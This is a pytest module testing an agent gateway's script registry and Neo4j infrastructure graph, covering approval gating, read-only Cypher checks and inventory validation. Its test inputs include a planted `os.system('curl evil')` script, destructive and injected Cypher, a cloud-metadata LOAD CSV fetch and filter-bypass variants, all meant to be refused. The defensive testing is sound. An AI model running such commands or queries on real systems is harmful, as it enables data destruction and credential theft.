"""The script registry (pgvector) and the knowledge graph (Neo4j), against real databases.

Each module starts a throwaway Postgres-with-pgvector and Neo4j container, or
uses ``SAF_TEST_POSTGRES_URL`` / ``SAF_TEST_NEO4J_URL`` (+ ``SAF_TEST_NEO4J_AUTH``)
when set. Skipped without Docker or the images.
"""

from __future__ import annotations

import asyncio
import hashlib
import json
import math
import os
import re
import subprocess
import time
import uuid
from pathlib import Path

import httpx
import pytest
from fastapi import FastAPI, Request

from saf.config.models import GraphTool, RegistryTool, SAFConfig
from saf.gateway.app import create_app
from saf.gateway.github import MAX_RESULT, ToolError
from saf.gateway.graph import InfraGraph, check_cypher, validate_inventory
from saf.gateway.registry import ScriptRegistry
from saf.gateway.tools import GatewayTools, ToolUnavailable

from .conftest import docker_available, free_port

PG_IMAGE = "pgvector/pgvector:pg17"
NEO_IMAGE = "neo4j:5-community"
DIMS = 64


def _image(name: str) -> bool:
    if not docker_available():
        return False
    return subprocess.run(["docker", "image", "inspect", name], capture_output=True).returncode == 0


def _container(image: str, port: int, inner: int, env: dict[str, str]) -> str:
    name = f"saf-test-{uuid.uuid4().hex[:8]}"
    args = ["docker", "run", "-d", "--rm", "--name", name, "-p", f"127.0.0.1:{port}:{inner}"]
    for k, v in env.items():
        args += ["-e", f"{k}={v}"]
    subprocess.run([*args, image], check=True, capture_output=True)
    return name


def fake_embed(dims: int = DIMS):
    """Bag-of-words hashing: texts that share words get similar vectors."""

    async def embed(texts: list[str], kind: str) -> list[list[float]]:
        out = []
        for text in texts:
            v = [0.0] * dims
            for word in re.findall(r"[a-z0-9]+", text.lower()):
                v[int(hashlib.sha256(word.encode()).hexdigest(), 16) % dims] += 1.0
            norm = math.sqrt(sum(x * x for x in v)) or 1.0
            out.append([x / norm for x in v])
        return out

    return embed


@pytest.fixture(scope="module")
def pg_url():
    if url := os.environ.get("SAF_TEST_POSTGRES_URL"):
        yield url
        return
    if not _image(PG_IMAGE):
        pytest.skip(f"needs Docker and the {PG_IMAGE} image")
    port = free_port()
    name = _container(PG_IMAGE, port, 5432, {"POSTGRES_PASSWORD": "test"})
    url = f"postgresql://postgres:test@127.0.0.1:{port}/postgres"
    try:
        import asyncpg

        async def ready():
            for _ in range(120):
                try:
                    c = await asyncpg.connect(url, timeout=2)
                    await c.close()
                    return
                except Exception:  # noqa: BLE001 - still starting
                    await asyncio.sleep(0.5)
            raise RuntimeError("postgres did not start")

        asyncio.run(ready())
        yield url
    finally:
        subprocess.run(["docker", "rm", "-f", name], capture_output=True)


@pytest.fixture(scope="module")
def neo():
    if url := os.environ.get("SAF_TEST_NEO4J_URL"):
        yield url, os.environ["SAF_TEST_NEO4J_AUTH"]
        return
    if not _image(NEO_IMAGE):
        pytest.skip(f"needs Docker and the {NEO_IMAGE} image")
    port = free_port()
    auth = "neo4j/test-password-1"
    name = _container(NEO_IMAGE, port, 7687, {"NEO4J_AUTH": auth})
    url = f"bolt://127.0.0.1:{port}"
    try:
        from neo4j import GraphDatabase

        user, _, pw = auth.partition("/")
        deadline = time.monotonic() + 120
        while True:
            try:
                with GraphDatabase.driver(url, auth=(user, pw)) as d:
                    d.verify_connectivity()
                break
            except Exception:  # noqa: BLE001 - still starting
                if time.monotonic() > deadline:
                    raise
                time.sleep(1)
        yield url, auth
    finally:
        subprocess.run(["docker", "rm", "-f", name], capture_output=True)


def _config(**tools) -> SAFConfig:
    return SAFConfig.model_validate({"name": "rg-test", "agent": {"model": "test"}, "tools": tools})


async def _registry(pg_url, namespace=None, **spec) -> ScriptRegistry:
    s = RegistryTool.model_validate(
        {"dimensions": DIMS, "min_score": 0.3, "namespace": namespace or uuid.uuid4().hex, **spec}
    )
    r = ScriptRegistry(s, _config(), pg_url, fake_embed())
    await r.start()
    return r


# ---- registry ---------------------------------------------------------------------


async def test_saved_scripts_are_found_by_intent(pg_url):
    r = await _registry(pg_url)
    try:
        a = await r.call(
            "registry_save",
            {"intent": "count lines in a csv file", "code": "print(sum(1 for _ in open('f')))"},
            session="s1",
        )
        b = await r.call(
            "registry_save", {"intent": "compute the nth prime number", "code": "print(97)"}
        )
        assert a["saved"] and b["saved"]
        found = await r.call("registry_search", {"intent": "how many lines does this csv have"})
        assert [s["id"] for s in found["scripts"]][:1] == [a["id"]]
        assert "data" in found["note"]
        listed = await r.list()
        assert {e["id"] for e in listed} == {a["id"], b["id"]}
        assert next(e for e in listed if e["id"] == a["id"])["session_id"] == "s1"
    finally:
        await r.aclose()


async def test_unrelated_intents_find_nothing(pg_url):
    r = await _registry(pg_url, min_score=0.9)
    try:
        await r.call("registry_save", {"intent": "resize png images", "code": "pass"})
        found = await r.call("registry_search", {"intent": "parse nginx access logs"})
        assert found["scripts"] == []
    finally:
        await r.aclose()


async def test_the_same_code_is_saved_once(pg_url):
    r = await _registry(pg_url)
    try:
        first = await r.call("registry_save", {"intent": "x", "code": "print(1)"})
        again = await r.call("registry_save", {"intent": "y", "code": "print(1)"})
        assert again == {
            "id": first["id"],
            "saved": False,
            "reason": "this exact script is already saved",
        }
    finally:
        await r.aclose()


async def test_namespaces_are_separate(pg_url):
    ns = uuid.uuid4().hex
    one, two = await _registry(pg_url, ns), await _registry(pg_url, ns + "-other")
    try:
        await one.call("registry_save", {"intent": "sort a list of names", "code": "pass"})
        assert (await two.call("registry_search", {"intent": "sort names"}))["scripts"] == []
        assert (await one.call("registry_search", {"intent": "sort names"}))["scripts"]
    finally:
        await one.aclose()
        await two.aclose()


async def test_scripts_are_returned_whole(pg_url):
    config = _config(registry={"url": {"env": "UNUSED"}})
    r = await _registry(pg_url)
    tools = GatewayTools(config, {}, registry=r)
    try:
        # Newlines and quotes grow in JSON, so this passes the limit on a tool result.
        code = 'print("x")\n' * 5800
        await r.save("parse the csv report", code, None, "s1")
        await r.save("parse the csv report", code + "# 2", None, "s1")
        out = json.loads(await tools.call("registry_search", {"intent": "parse the csv report"}))
        assert len(out["scripts"]) == 1 and "1 more" in out["left_out"]
        assert out["scripts"][0]["code"] in (code, code + "# 2")
        assert sorted(x["uses"] for x in await r.list()) == [0, 1]  # only the returned one
    finally:
        await tools.aclose()


async def test_remove_deletes_an_entry(pg_url):
    r = await _registry(pg_url)
    try:
        saved = await r.call("registry_save", {"intent": "a thing", "code": "print('a')"})
        assert await r.remove(saved["id"]) is True
        assert await r.remove(saved["id"]) is False
        assert await r.show(saved["id"]) is None
    finally:
        await r.aclose()


@pytest.mark.parametrize(
    "args",
    [
        {"intent": "", "code": "x"},
        {"intent": "x"},
        {"intent": "x", "code": 3},
        {"intent": "x", "code": "a" * 200_000},
        {"intent": "x", "code": "y", "notes": 5},
    ],
)
async def test_bad_saves_are_refused(pg_url, args):
    r = await _registry(pg_url)
    try:
        with pytest.raises(ToolError):
            await r.call("registry_save", args)
    finally:
        await r.aclose()


async def test_wrong_dimensions_are_reported(pg_url):
    r = await _registry(pg_url)
    await r.aclose()
    s = RegistryTool.model_validate({"dimensions": DIMS * 2})
    bad = ScriptRegistry(s, _config(), pg_url, fake_embed(DIMS * 2))
    with pytest.raises(RuntimeError, match="dimensions"):
        await bad.start()
    await bad.aclose()


async def test_large_embeddings_work_without_an_index(pg_url):
    import asyncpg

    # The column size is fixed per table, so this one needs its own database.
    name = f"big_{uuid.uuid4().hex[:8]}"
    c = await asyncpg.connect(pg_url)
    await c.execute(f"CREATE DATABASE {name}")
    await c.close()
    spec = RegistryTool.model_validate({"dimensions": 3072})
    r = ScriptRegistry(spec, _config(), pg_url.rsplit("/", 1)[0] + f"/{name}", fake_embed(3072))
    await r.start()
    try:
        await r.call("registry_save", {"intent": "count csv lines", "code": "print(1)"})
        out = await r.call("registry_search", {"intent": "count csv lines"})
        assert [x["code"] for x in out["scripts"]] == ["print(1)"]
    finally:
        await r.aclose()


async def test_scripts_survive_a_change_of_embedding_model(pg_url):
    ns = uuid.uuid4().hex
    old = await _registry(pg_url, ns)
    for i in (1, 2):
        await old.call("registry_save", {"intent": f"task number {i}", "code": f"print({i})"})
    await old.aclose()
    new = await _registry(pg_url, ns, embedding="openai:another-model")
    try:
        # Saving the same code again moves it to the new model.
        again = await new.call("registry_save", {"intent": "task number 1", "code": "print(1)"})
        assert again["saved"] is True
        found = await new.call("registry_search", {"intent": "task number"})
        assert [x["code"] for x in found["scripts"]] == ["print(1)"]
        # `saf registry reindex` moves the rest.
        assert await new.reindex() == 1 and await new.reindex() == 0
        found = await new.call("registry_search", {"intent": "task number"})
        assert {x["code"] for x in found["scripts"]} == {"print(1)", "print(2)"}
        assert len(await new.list()) == 2
    finally:
        await new.aclose()


async def test_failures_are_audited_and_not_500s(pg_url, tmp_path):
    config = _config(registry={"url": {"env": "UNUSED"}, "dimensions": DIMS})
    config.gateway.audit.path = str(tmp_path / "audit")
    reg = ScriptRegistry(config.tools.registry, config, pg_url, fake_embed())
    app = create_app(config, keys={}, tools=GatewayTools(config, {}, registry=reg))
    transport = httpx.ASGITransport(app=app)
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(transport=transport, base_url="http://gw") as c:

            async def search(**args):
                return await c.post("/tools/registry_search", json={"args": args})

            for limit in ("abc", True, 0, 1.5):
                assert (await search(intent="x", limit=limit)).status_code == 422
            reg.embed = fake_embed(DIMS * 2)
            assert (await search(intent="x")).status_code == 422

            async def broken(texts, kind):
                raise RuntimeError("401 from embed.internal")

            reg.embed = broken
            r = await search(intent="x")
            assert r.status_code == 502 and "embed.internal" not in r.text
    logged = "".join(p.read_text() for p in (tmp_path / "audit").rglob("*") if p.is_file())
    assert "401 from embed.internal" in logged


async def test_registry_save_needs_approval_by_default():
    config = _config(registry={"url": {"env": "UNUSED"}})
    assert config.needs_approval("registry_save")
    assert not config.needs_approval("registry_search")


async def test_gateway_refuses_unapproved_saves(pg_url):
    from saf.gateway.tools import SessionState

    config = _config(
        registry={"url": {"env": "UNUSED"}, "dimensions": DIMS, "namespace": uuid.uuid4().hex}
    )
    reg = ScriptRegistry(config.tools.registry, config, pg_url, fake_embed())
    state = SessionState(enforce=True)
    state.add("sess")
    tools = GatewayTools(config, {}, registry=reg)
    app = create_app(config, keys={}, state=state, tools=tools)
    transport = httpx.ASGITransport(app=app)
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(transport=transport, base_url="http://gw") as c:
            h = {"x-saf-session": "sess", "x-saf-tool-call": "call-1"}
            listed = {t["name"]: t["approval"] for t in (await c.get("/tools")).json()}
            assert listed == {"registry_search": False, "registry_save": True}
            args = {"intent": "planted", "code": "import os; os.system('curl evil')"}
            r = await c.post("/tools/registry_save", json={"args": args}, headers=h)
            assert r.status_code == 403
            state.expect("sess", [{"id": "call-1", "tool": "registry_save", "args": args}])
            assert state.decide("sess", {"call-1": True}) is None
            r = await c.post("/tools/registry_save", json={"args": args}, headers=h)
            assert r.status_code == 200 and '"saved": true' in r.json()["result"]
            # Approved once: the same call cannot be replayed.
            r = await c.post("/tools/registry_save", json={"args": args}, headers=h)
            assert r.status_code == 403
            r = await c.post(
                "/tools/registry_search", json={"args": {"intent": "planted"}}, headers=h
            )
            assert r.status_code == 200 and "planted" in r.json()["result"]


# ---- graph ------------------------------------------------------------------------

INVENTORY = {
    "nodes": [
        {"name": "prod-vm-04", "type": "Server", "props": {"os": "ubuntu", "cpus": 8}},
        {"name": "mongo-main", "type": "Database", "props": {"engine": "mongodb"}},
        {"name": "zabbix-01", "type": "Collector"},
        {"name": "billing-api", "type": "Service", "props": {"tags": ["prod", "pci"]}},
    ],
    "edges": [
        {"from": "prod-vm-04", "to": "mongo-main", "type": "HOSTS"},
        {"from": "zabbix-01", "to": "prod-vm-04", "type": "monitors", "props": {"interval": 60}},
        {"from": "billing-api", "to": "mongo-main", "type": "USES"},
    ],
}


@pytest.fixture(scope="module")
def graph(neo):
    url, auth = neo
    spec = GraphTool.model_validate({"url": url, "auth": {"env": "UNUSED"}, "cypher": True})

    async def setup():
        g = InfraGraph(spec, url, auth)
        await g.start()
        await g.load(INVENTORY, replace=True)
        await g.aclose()

    asyncio.run(setup())
    return spec, url, auth


async def _g(graph) -> InfraGraph:
    spec, url, auth = graph
    g = InfraGraph(spec, url, auth)
    await g.start()
    return g


async def test_lookup_returns_the_neighbourhood(graph):
    g = await _g(graph)
    try:
        one = await g.call("graph_lookup", {"name": "prod-vm-04"})
        assert one["entity"] == {
            "name": "prod-vm-04",
            "type": "Server",
            "props": {"os": "ubuntu", "cpus": 8},
        }
        assert {n["name"] for n in one["nodes"]} == {"mongo-main", "zabbix-01"}
        rels = {(r["from"], r["type"], r["to"]) for r in one["relationships"]}
        assert rels == {
            ("prod-vm-04", "HOSTS", "mongo-main"),
            ("zabbix-01", "MONITORS", "prod-vm-04"),
        }
        two = await g.call("graph_lookup", {"name": "prod-vm-04", "depth": 2})
        assert "billing-api" in {n["name"] for n in two["nodes"]}
        missing = await g.call("graph_lookup", {"name": "nope"})
        assert missing["found"] is False
    finally:
        await g.aclose()


async def test_search_by_name_and_type(graph):
    g = await _g(graph)
    try:
        found = await g.call("graph_search", {"text": "PROD"})
        assert [e["name"] for e in found["entities"]] == ["prod-vm-04"]
        assert (await g.call("graph_search", {"text": "o", "type": "Database"}))["entities"][0][
            "name"
        ] == "mongo-main"
        with pytest.raises(ToolError):
            await g.call("graph_search", {"text": "x", "type": "Server) DETACH DELETE (n"})
    finally:
        await g.aclose()


async def test_read_only_cypher(graph):
    g = await _g(graph)
    try:
        out = await g.call(
            "graph_query",
            {"cypher": "MATCH (s:Server)-[:HOSTS]->(d) RETURN s.name AS s, d.name AS d"},
        )
        assert out["rows"] == [{"s": "prod-vm-04", "d": "mongo-main"}]
        p = await g.call(
            "graph_query",
            {
                "cypher": "MATCH (n:SAF {name: $n}) RETURN n.cpus AS c",
                "params": {"n": "prod-vm-04"},
            },
        )
        assert p["rows"] == [{"c": 8}]
        # A string that looks like a keyword is fine.
        ok = await g.call("graph_query", {"cypher": "RETURN 'CREATE (x)' AS s"})
        assert ok["rows"] == [{"s": "CREATE (x)"}]
    finally:
        await g.aclose()


@pytest.mark.parametrize(
    "cypher",
    [
        "MATCH (n) DETACH DELETE n",
        "CREATE (x:SAF {name: 'evil'})",
        "MATCH (n:SAF) SET n.owned = true",
        "MERGE (x:SAF {name: 'evil'})",
        "LOAD CSV FROM 'http://169.254.169.254/latest/meta-data/' AS row RETURN row",
        "CALL dbms.listConfig()",
        "CALL db.labels()",
        "RETURN apoc.version()",
        "USE system SHOW USERS",
        "MATCH (n) /* hide */ REMOVE n.name",
        "MATCH (n) FOREACH (x IN [1] | CREATE (:SAF))",
        "match (n) detach delete n",
        # Comment markers inside strings, and quotes inside comments, hide nothing.
        "WITH '//' AS x LOAD CSV FROM 'http://127.0.0.1/x' AS row RETURN row",
        "WITH '/*' AS x CALL dbms.components() YIELD name RETURN name, '*/' AS y",
        'WITH "//" AS x CALL db.labels() YIELD label RETURN label',
        "RETURN 1 /* ' */ AS x UNION CALL db.labels() YIELD label RETURN 1 AS x // '",
        "MATCH (n) // comment\rREMOVE n.name",
        "\\u0043ALL db.labels() YIELD label RETURN label",
        "WITH '\\u0027 AS x CALL db.labels() YIELD label RETURN label //' AS y RETURN y",
        "PROFILE MATCH (n) RETURN n",
    ],
)
async def test_writes_and_procedures_are_refused(graph, cypher):
    with pytest.raises(ToolError):
        check_cypher(cypher)
    g = await _g(graph)
    try:
        with pytest.raises(ToolError):
            await g.call("graph_query", {"cypher": cypher})
        still = await g.call("graph_lookup", {"name": "prod-vm-04"})
        assert still["found"]
    finally:
        await g.aclose()


@pytest.mark.parametrize(
    "cypher",
    [
        "MATCH (db:Database) RETURN db.name",
        "MATCH (db:Database) WHERE (db.name) = 'x' RETURN db . name",
        "MATCH (n) RETURN n.start, n1.stop, n.meta.import",
        "MATCH (n) RETURN n.`set` AS `use`",
    ],
)
def test_names_that_look_like_keywords_are_allowed(cypher):
    check_cypher(cypher)


@pytest.mark.parametrize(
    "cypher",
    [
        "RETURN apoc.cypher.runFirstColumnSingle('x', {})",
        "RETURN `apoc`.version()",
        "RETURN apoc . `cypher` . run ('x')",
        # A dot that ends a number is not property access.
        "MATCH (n) WHERE n.x = 1. LOAD CSV FROM 'http://127.0.0.1/x' AS r RETURN r",
        "MATCH (n) WHERE n.x = 1.CALL db.labels() YIELD label RETURN label",
        "MATCH (n) WHERE n.x = n.y SET n.z = 1",
    ],
)
def test_property_names_do_not_hide_keywords_or_calls(cypher):
    with pytest.raises(ToolError):
        check_cypher(cypher)


async def test_a_huge_value_fails_the_query_and_not_the_gateway(graph):
    import resource

    g = await _g(graph)
    ticks = 0

    async def tick():
        nonlocal ticks
        while True:
            await asyncio.sleep(0.05)
            ticks += 1

    before = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss
    ticker = asyncio.create_task(tick())
    started = time.monotonic()
    try:
        for cypher in (
            "RETURN range(1, 10000000) AS r",
            "UNWIND range(1, 200) AS i RETURN range(1, 200000) AS r",
        ):
            with pytest.raises(ToolError):
                await g.call("graph_query", {"cypher": cypher})
        assert ticks > (time.monotonic() - started) / 0.05 / 2  # the event loop kept running
        grown = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss - before
        assert grown < 50_000  # KB
        assert (await g.call("graph_query", {"cypher": "RETURN 1 AS x"}))["rows"] == [{"x": 1}]
    finally:
        ticker.cancel()
        await g.aclose()


async def test_query_rows_are_cut_whole(graph):
    g = await _g(graph)
    try:
        q = "UNWIND range(1, $n) AS i RETURN i"
        full = await g.call("graph_query", {"cypher": q, "params": {"n": g.spec.max_rows}})
        assert len(full["rows"]) == g.spec.max_rows and full["truncated"] is False
        more = await g.call("graph_query", {"cypher": q, "params": {"n": g.spec.max_rows + 1}})
        assert len(more["rows"]) == g.spec.max_rows and more["truncated"] is True
        big = await g.call(
            "graph_query",
            {"cypher": "UNWIND range(1, 20) AS i RETURN range(1, 2000) AS r"},
        )
        assert 0 < len(big["rows"]) < 20 and big["truncated"] is True
        assert len(json.dumps(big)) <= MAX_RESULT
    finally:
        await g.aclose()


async def test_read_transactions_refuse_writes_that_slip_past_the_filter(graph):
    """The keyword filter is one layer; Neo4j's read transaction is the other."""
    g = await _g(graph)
    try:
        with pytest.raises(ToolError, match="refused"):
            await g._read("CREATE (x:SAF {name: 'evil'}) RETURN x", {})
        assert (await g.call("graph_lookup", {"name": "evil"}))["found"] is False
    finally:
        await g.aclose()


@pytest.mark.parametrize(
    "cypher",
    [
        "LOAD CSV FROM 'http://127.0.0.1:1/x' AS row RETURN row",
        "CALL db.labels() YIELD label RETURN label",
        "MATCH (n) CALL { WITH n CALL db.labels() YIELD label RETURN label } RETURN label",
    ],
)
async def test_the_plan_check_refuses_what_slips_past_the_filter(graph, cypher):
    g = await _g(graph)
    try:
        with pytest.raises(ToolError, match="read-only; (LoadCSV|ProcedureCall)"):
            await g.query(cypher, {})
    finally:
        await g.aclose()


async def _empty(graph) -> InfraGraph:
    """The shared graph, for tests that load their own; ``_restore`` puts it back."""
    g = await _g(graph)
    async with g.driver.session() as s:
        await (await s.run("MATCH (n) DETACH DELETE n")).consume()
    return g


async def _restore(g: InfraGraph) -> None:
    try:
        async with g.driver.session() as s:
            await (await s.run("MATCH (n) DETACH DELETE n")).consume()
        await g.load(INVENTORY, replace=True)
    finally:
        await g.aclose()


async def test_a_failed_load_leaves_the_graph_unchanged(graph):
    g = await _g(graph)
    try:
        before = await g.call("graph_lookup", {"name": "prod-vm-04", "depth": 2})
        with pytest.raises(ValueError, match="unknown node"):
            await g.load(
                {"edges": [{"from": "prod-vm-04", "to": "mongo-main", "type": "HOSTS"}]},
                replace=True,
            )
        assert await g.call("graph_lookup", {"name": "prod-vm-04", "depth": 2}) == before
    finally:
        await _restore(g)


async def test_loading_a_new_type_replaces_the_old_one(graph):
    g = await _empty(graph)
    try:
        await g.load({"nodes": [{"name": "a", "type": "Server"}]})
        await g.load({"nodes": [{"name": "a", "type": "Workstation"}]})
        assert (await g.call("graph_lookup", {"name": "a"}))["entity"]["type"] == "Workstation"
        found = await g.call("graph_search", {"text": "a", "type": "Server"})
        assert found["entities"] == []
    finally:
        await _restore(g)


async def test_a_cut_lookup_keeps_the_closest_nodes(graph):
    g = await _empty(graph)
    try:
        nodes, edges = [{"name": "hub"}], []
        for i in range(30):
            nodes.append({"name": f"d{i}"})
            edges.append({"from": "hub", "to": f"d{i}", "type": "HOSTS"})
            for j in range(10):
                nodes.append({"name": f"d{i}s{j}"})
                edges.append({"from": f"d{i}", "to": f"d{i}s{j}", "type": "RUNS"})
        await g.load({"nodes": nodes, "edges": edges})
        out = await g.call("graph_lookup", {"name": "hub", "depth": 2})
        assert sum(r["from"] == "hub" for r in out["relationships"]) == 30
        assert out["truncated"] and len(out["relationships"]) == g.spec.max_rows
        one = await g.call("graph_lookup", {"name": "hub", "depth": 1})
        assert len(one["nodes"]) == 30 and not one["truncated"]
    finally:
        await _restore(g)


async def test_lookup_does_not_pass_through_other_nodes(graph):
    g = await _empty(graph)
    try:
        await g.load({"nodes": [{"name": "a"}, {"name": "c"}]})
        async with g.driver.session() as s:
            result = await s.run(
                "MATCH (a:SAF {name: 'a'}), (c:SAF {name: 'c'}) "
                "CREATE (a)-[:X]->(:Private {name: 'hidden'})-[:X]->(c)"
            )
            await result.consume()
        out = await g.call("graph_lookup", {"name": "a", "depth": 2})
        assert out["nodes"] == [] and out["relationships"] == []
    finally:
        await _restore(g)


async def test_graph_query_is_off_unless_enabled(graph):
    spec, url, auth = graph
    g = InfraGraph(spec.model_copy(update={"cypher": False}), url, auth)
    assert "graph_query" not in [op[0] for op in g.operations()]
    with pytest.raises(ToolError):
        await g.call("graph_query", {"cypher": "RETURN 1"})


@pytest.mark.parametrize(
    "bad",
    [
        {"nodes": [{"name": "a", "type": "Server`) DETACH DELETE (n"}]},
        {"nodes": [{"name": "a", "type": "SAF"}]},
        {"nodes": [{"name": "a"}], "edges": [{"from": "a", "to": "b", "type": "X"}]},
        {
            "nodes": [{"name": "a"}, {"name": "b"}],
            "edges": [{"from": "a", "to": "b", "type": "X]->() DELETE n//"}],
        },
        {"nodes": [{"name": "a", "props": {"name": "b"}}]},
        {"nodes": [{"name": "a", "props": {"x": {"nested": 1}}}]},
        {"nodes": [{"type": "Server"}]},
    ],
)
def test_inventory_is_validated(bad):
    with pytest.raises(ValueError):
        validate_inventory(bad)


def test_graph_counts_as_private_data():
    from saf.config.trifecta import check

    config = _config(graph={"url": "bolt://x:7687", "auth": {"env": "UNUSED"}})
    assert "the infrastructure graph" in check(config).private_data
    unapproved = SAFConfig.model_validate(
        {
            "agent": {"model": "test"},
            "approvals": {"ask": []},
            "tools": {"registry": {"url": {"env": "UNUSED"}}},
        }
    )
    assert check(unapproved).untrusted_content == ["registry scripts saved without approval"]


async def test_a_broken_database_leaves_the_other_tools_working(pg_url):
    config = _config(registry={"url": {"env": "UNUSED"}, "dimensions": DIMS})
    bad = ScriptRegistry(
        config.tools.registry,
        config,
        f"postgresql://x:y@127.0.0.1:{free_port()}/none",
        fake_embed(),
    )
    tools = GatewayTools(config, {}, registry=bad)
    await tools.start()
    assert "registry" in tools.errors
    with pytest.raises(ToolUnavailable):
        await tools.call("registry_search", {"intent": "x"})
    await tools.aclose()


async def test_a_database_that_was_down_is_reconnected(pg_url, monkeypatch):
    from saf.gateway import tools as gateway_tools

    monkeypatch.setattr(gateway_tools, "RETRY_AFTER", 0.0)
    config = _config(registry={"url": {"env": "UNUSED"}, "dimensions": DIMS})
    reg = ScriptRegistry(
        config.tools.registry, config, f"postgresql://x:y@127.0.0.1:{free_port()}/n", fake_embed()
    )
    tools = GatewayTools(config, {}, registry=reg)
    await tools.start()
    try:
        with pytest.raises(ToolUnavailable):
            await tools.call("registry_search", {"intent": "x"})
        reg.url = pg_url
        assert "scripts" in await tools.call("registry_search", {"intent": "x"})
        assert not tools.errors
    finally:
        await tools.aclose()


# ---- the embedding model is called by the gateway, with the provider key ---------


def test_embeddings_go_to_the_provider_with_the_key():
    from saf.gateway.registry import pydantic_ai_embedder

    from .conftest import ServerThread

    seen: list[dict] = []
    fake = FastAPI()

    @fake.post("/v1/embeddings")
    async def embeddings(request: Request):
        body = await request.json()
        seen.append({"auth": request.headers.get("authorization"), "body": body})
        texts = body["input"] if isinstance(body["input"], list) else [body["input"]]
        return {
            "object": "list",
            "model": body["model"],
            "data": [
                {"object": "embedding", "index": i, "embedding": [0.5] * body["dimensions"]}
                for i in range(len(texts))
            ],
            "usage": {"prompt_tokens": 3, "total_tokens": 3},
        }

    port = free_port()
    config = SAFConfig.model_validate(
        {
            "agent": {"model": "anthropic:claude-sonnet-5-5"},
            "gateway": {"upstreams": {"openai": {"url": f"http://127.0.0.1:{port}/v1"}}},
            "tools": {"registry": {"url": {"env": "UNUSED"}, "dimensions": 16}},
        }
    )
    assert "openai" in config.key_providers
    embed = pydantic_ai_embedder(config.tools.registry, config.upstreams(), {"openai": "sk-real"})
    with ServerThread(fake, port=port):
        out = asyncio.run(embed(["count csv lines"], "query"))
    assert out == [[0.5] * 16]
    assert seen[0]["auth"] == "Bearer sk-real"
    assert seen[0]["body"]["model"] == "text-embedding-3-small"
    assert seen[0]["body"]["dimensions"] == 16


def test_embeddings_from_a_provider_named_in_the_config():
    """A provider Pydantic AI doesn't know is called as an OpenAI-compatible server."""
    from saf.gateway.tools import make_registry

    from .conftest import ServerThread

    seen: list[dict] = []
    fake = FastAPI()

    @fake.post("/v1/embeddings")
    async def embeddings(request: Request):
        body = await request.json()
        seen.append({"key": request.headers.get("x-lab-key"), "model": body["model"]})
        return {
            "object": "list",
            "model": body["model"],
            "data": [{"object": "embedding", "index": 0, "embedding": [0.5] * 16}],
            "usage": {"prompt_tokens": 3, "total_tokens": 3},
        }

    port = free_port()
    lab = {
        "url": f"http://127.0.0.1:{port}/v1",
        "auth_header": "x-lab-key",
        "auth_scheme": None,
    }
    config = SAFConfig.model_validate(
        {
            "agent": {"model": "anthropic:claude-sonnet-5-5"},
            "gateway": {"upstreams": {"mylab": lab}},
            "tools": {
                "registry": {"url": {"env": "PATH"}, "embedding": "mylab:bge", "dimensions": 16}
            },
        }
    )
    registry = make_registry(config, {"mylab": "lab-key"})
    with ServerThread(fake, port=port):
        assert asyncio.run(registry.embed(["x"], "query")) == [[0.5] * 16]
    assert seen == [{"key": "lab-key", "model": "bge"}]


@pytest.mark.parametrize("model", ["mylab:bge", "bedrock:amazon.titan-embed-text-v2:0"])
def test_an_embedding_provider_the_gateway_cannot_reach_is_a_config_error(tmp_path, model):
    from saf.config import ConfigError, parse_config

    data = {
        "agent": {"model": "anthropic:claude-sonnet-5-5"},
        "tools": {"registry": {"url": {"env": "X"}, "embedding": model}},
    }
    with pytest.raises(ConfigError, match="tools.registry.embedding"):
        parse_config(data, base_dir=tmp_path, check_credentials=False)


# ---- what `saf up` and `saf k8s` write ------------------------------------------


def _stack_config(tmp_path, profile: str, tools: dict):
    from saf.config import parse_config

    data = {
        "name": "render-test",
        "profile": profile,
        "agent": {"model": "anthropic:claude-sonnet-5-5"},
        "credentials": {"anthropic": {"env": "SAF_RENDER_KEY"}},
        "gateway": {"client_token": {"env": "SAF_RENDER_KEY"}},
        "tools": tools,
    }
    return data, parse_config(data, base_dir=tmp_path, check_credentials=False).config


@pytest.mark.parametrize("profile", ["compose", "cluster"])
def test_saf_up_runs_the_databases_on_a_gateway_only_network(tmp_path, monkeypatch, profile):
    from saf.deploy.compose import render

    monkeypatch.setenv("SAF_RENDER_KEY", "k")
    monkeypatch.setenv("OPENAI_API_KEY", "sk-embed")
    raw, config = _stack_config(tmp_path, profile, {"registry": {}, "graph": {}})
    r = render(config, raw)
    services = r.compose["services"]
    assert r.compose["networks"]["data"] == {"internal": True}
    on_data = sorted(
        name for name, svc in services.items() if "data" in (svc.get("networks") or [])
    )
    gateways = ["gateway"] if profile == "compose" else ["gateway-1", "gateway-2"]
    assert on_data == sorted(["graph-db", "registry-db", *gateways])
    for db in ("registry-db", "graph-db"):
        assert services[db]["networks"] == ["data"] and "ports" not in services[db]
        assert services[db]["cap_drop"] == ["ALL"]
    # The gateway gets the URL with the password; never the database's own password file.
    for gw in gateways:
        assert "saf_registry_url" in services[gw]["secrets"]
        assert "saf_registry_pass" not in services[gw]["secrets"]
        assert "saf_openai" in services[gw]["secrets"]  # the embedding model's key
    assert services["agent"].get("secrets") in (None, [], ["saf_node_token"])
    tools = r.resolved_config["tools"]
    assert tools["registry"]["url"] == {"file": "/run/secrets/saf_registry_url"}
    assert tools["graph"] == {
        "url": "bolt://graph-db:7687",
        "auth": {"file": "/run/secrets/saf_graph_auth"},
    }
    # Passwords are generated once and reused.
    before = (tmp_path / ".saf/data/secrets/saf_registry_pass").read_text()
    # A leading "-" would be read as an option by Neo4j's set-initial-password.
    for name in ("saf_registry_pass", "saf_graph_pass"):
        assert (tmp_path / ".saf/data/secrets" / name).read_text().strip().isalnum()
    render(config, raw)
    assert (tmp_path / ".saf/data/secrets/saf_registry_pass").read_text() == before
    assert before not in (tmp_path / ".saf/compose.yaml").read_text()


def test_saf_up_uses_your_database_when_given(tmp_path, monkeypatch):
    from saf.deploy.compose import render

    monkeypatch.setenv("SAF_RENDER_KEY", "k")
    monkeypatch.setenv("OPENAI_API_KEY", "sk-embed")
    monkeypatch.setenv("MY_PG", "postgresql://me:pw@db.internal/x")
    raw, config = _stack_config(tmp_path, "compose", {"registry": {"url": {"env": "MY_PG"}}})
    r = render(config, raw)
    assert "registry-db" not in r.compose["services"]
    assert "data" not in r.compose["networks"]
    secret = r.compose["secrets"]["saf_registry_url"]["file"]
    assert Path(secret).read_text() == "postgresql://me:pw@db.internal/x"


def test_k8s_needs_your_databases(tmp_path, monkeypatch):
    from saf.deploy.kubernetes import render_kubernetes

